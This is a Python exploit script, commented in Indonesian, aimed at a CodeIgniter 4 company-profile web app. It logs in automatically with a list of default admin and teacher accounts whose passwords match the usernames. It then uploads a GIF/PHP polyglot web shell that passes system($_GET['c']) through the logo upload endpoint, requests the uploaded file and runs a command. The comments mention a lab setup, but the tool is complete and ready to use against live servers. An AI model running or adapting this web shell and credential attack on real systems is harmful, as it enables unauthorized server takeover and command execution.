#!/usr/bin/env python3
# Exploit upload shell comproci4 - OTOMATIS
# Login otomatis (admin + guru), upload polyGIF ke Konfigurasi::logo, verifikasi, eksekusi

# BUG: app/Controllers/Admin/Konfigurasi.php::logo()
#   $namabaru = $avatar->getName();                    <- nama file dari klien
#   mime_in[logo,image/jpg,image/jpeg,image/gif,image/png]  <- validasi dari ISI file
#   -> polyGIF (header GIF + badan PHP) lolos validasi, tersimpan sebagai .php

# CATATAN LAB: _router.php menyajikan .php sebagai source (octet-stream),
#   jadi eksekusi CMD tidak terlihat di lab. Di Apache/mod_php asli file akan dieksekusi.

import requests
import argparse
import os
import time

GIF_HDR = bytes([0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x01, 0x00, 0x01, 0x00, 0x80,
                0x00, 0x00, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x21, 0xf9, 0x04,
                0x00, 0x00, 0x00, 0x00, 0x2c, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00,
                0x01, 0x00, 0x00, 0x02, 0x02, 0x44, 0x01, 0x00, 0x3b])

# Marker dirakit runtime supaya string utuhnya TIDAK muncul di source file.
# Dengan begitu, marker hanya bisa muncul kalau PHP benar-benar dieksekusi.
PHP_CODE = (b'<?php echo "SHEL"."L_OK:"; system($_GET["c"]." 2>&1"); ?>')
GIF_POLY = GIF_HDR + PHP_CODE
MARKER = "SHELL_OK:"


def login(base, user, pwd):
    sess = requests.Session()
    r = sess.post(base + "/index.php/login",
                  data={"username": user, "password": pwd, "pengalihan": ""},
                  allow_redirects=False, timeout=15)
    ck = sess.cookies.get("ci_session")
    return ck, sess, r.status_code


def upload(base, sess, fn):
    r = sess.post(base + "/index.php/admin/konfigurasi/logo",
                  files={"logo": (fn, GIF_POLY, "image/gif")},
                  data={"id_konfigurasi": "1"},
                  allow_redirects=False, timeout=15)
    return r


def run_one(base, acc, base_fn, cmd, verbose=True):
    label = acc["label"]
    user = acc["user"]
    pwd = acc["pwd"]
    fn = base_fn + "_" + user + ".php"
    path = "/assets/upload/image/" + fn

    print("")
    print("=" * 62)
    print("[*] " + label + "  (" + user + "/" + pwd + ")")
    print("=" * 62)

    ck, sess, st = login(base, user, pwd)
    if not ck:
        print("  [-] LOGIN GAGAL (HTTP " + str(st) + ") - tidak ada ci_session")
        return {"label": label, "login": False, "upload": False, "exec": False}
    print("  [+] LOGIN OK (HTTP " + str(st) + ") - ci_session " + ck[:24] + "...")

    r = upload(base, sess, fn)
    print("  [*] UPLOAD -> HTTP " + str(r.status_code))
    if r.status_code == 500:
        try:
            msg = r.json().get("message", "")
            print("      (500 setelah move: " + msg[:70].replace("&quot;", chr(34)) + ")")
        except Exception:
            print("      (500 - cek respons manual)")

    time.sleep(0.8)
    v = sess.get(base + path, allow_redirects=False, timeout=15)
    print("  [*] VERIFY GET " + path + " -> HTTP " + str(v.status_code) +
          " / " + str(v.headers.get("Content-Type")))
    if v.status_code != 200:
        print("  [-] FILE TIDAK MENDARAT")
        return {"label": label, "login": True, "upload": False, "exec": False}
    landed = b"<?php" in v.content
    print("  [+] FILE MENDARAT (" + str(len(v.content)) + " bytes, PHP payload " +
          ("ADA" if landed else "TIDAK ADA") + " di dalam file)")

    e = sess.get(base + path + "?c=" + cmd, allow_redirects=False, timeout=15)
    executed = MARKER in e.text
    print("  [*] EKSEKUSI ?c=" + cmd + " -> HTTP " + str(e.status_code))
    if executed:
        idx = e.text.find(MARKER) + len(MARKER)
        out = e.text[idx:].strip()
        print("  [+] EKSEKUSI NYATA - output: " + out[:160])
    else:
        print("  [i] Belum tereksekusi (lab: .php disajikan sebagai source)")
        print("      Marker tidak ada di respons -> ini bukan eksekusi, cuma isi file.")
        if b"<?php" in e.content:
            print("      Konfirmasi: source file utuh terkirim, PHP tidak jalan di lab.")

    return {"label": label, "login": True, "upload": True, "exec": executed,
            "path": path}


def main():
    ap = argparse.ArgumentParser(
        description="Exploit upload shell comproci4 (otomatis, akun default)")
    ap.add_argument("-u", "--url", required=True,
                    help="URL target, mis. http://localhost/comproci4")
    ap.add_argument("--fn", default="up_auto", help="Prefix nama file (default up_auto)")
    ap.add_argument("--cmd", default="whoami", help="Perintah eksekusi (default whoami)")
    ap.add_argument("--user", default="", help="Batasi ke satu username")
    ap.add_argument("--guru-only", action="store_true", help="Hanya akun guru")
    ap.add_argument("--admin-only", action="store_true", help="Hanya akun admin")
    args = ap.parse_args()

    base = args.url.rstrip("/")

    accounts = [
        {"user": "andoyo", "pwd": "andoyo", "label": "ADMIN andoyo"},
        {"user": "auliana", "pwd": "auliana", "label": "ADMIN auliana"},
        {"user": "eflita", "pwd": "eflita", "label": "GURU eflita"},
        {"user": "siti", "pwd": "siti", "label": "GURU siti"},
        {"user": "fitriaryati", "pwd": "fitriaryati", "label": "GURU fitriaryati"},
        {"user": "okky", "pwd": "okky", "label": "GURU okky"},
    ]

    if args.user:
        accounts = [a for a in accounts if a["user"] == args.user]
        if not accounts:
            print("[-] Username tidak ada di daftar: " + args.user)
            return
    if args.guru_only:
        accounts = [a for a in accounts if a["label"].startswith("GURU")]
    if args.admin_only:
        accounts = [a for a in accounts if a["label"].startswith("ADMIN")]

    print("=" * 62)
    print(" EXPLOIT comproci4 - upload shell via Konfigurasi::logo")
    print(" Target : " + base)
    print(" Metode : login otomatis -> polyGIF -> /assets/upload/image/")
    print(" CMD    : " + args.cmd)
    print("=" * 62)

    results = []
    for acc in accounts:
        results.append(run_one(base, acc, args.fn, args.cmd))
        time.sleep(0.5)

    print("")
    print("=" * 62)
    print(" RINGKASAN")
    print("=" * 62)
    print("  {:<24} {:>6} {:>8} {:>6}".format("AKUN", "LOGIN", "UPLOAD", "EXEC"))
    for r in results:
        print("  {:<24} {:>6} {:>8} {:>6}".format(
            r["label"],
            "OK" if r.get("login") else "FAIL",
            "OK" if r.get("upload") else "FAIL",
            "OK" if r.get("exec") else "-"))
    ok = [r for r in results if r.get("upload")]
    ex = [r for r in results if r.get("exec")]
    print("")
    print("  Akun berhasil upload : " + str(len(ok)) + "/" + str(len(results)))
    print("  Akun eksekusi nyata  : " + str(len(ex)) + "/" + str(len(results)) +
          (" (lab tidak eksekusi .php)" if not ex else ""))


if __name__ == "__main__":
    main()
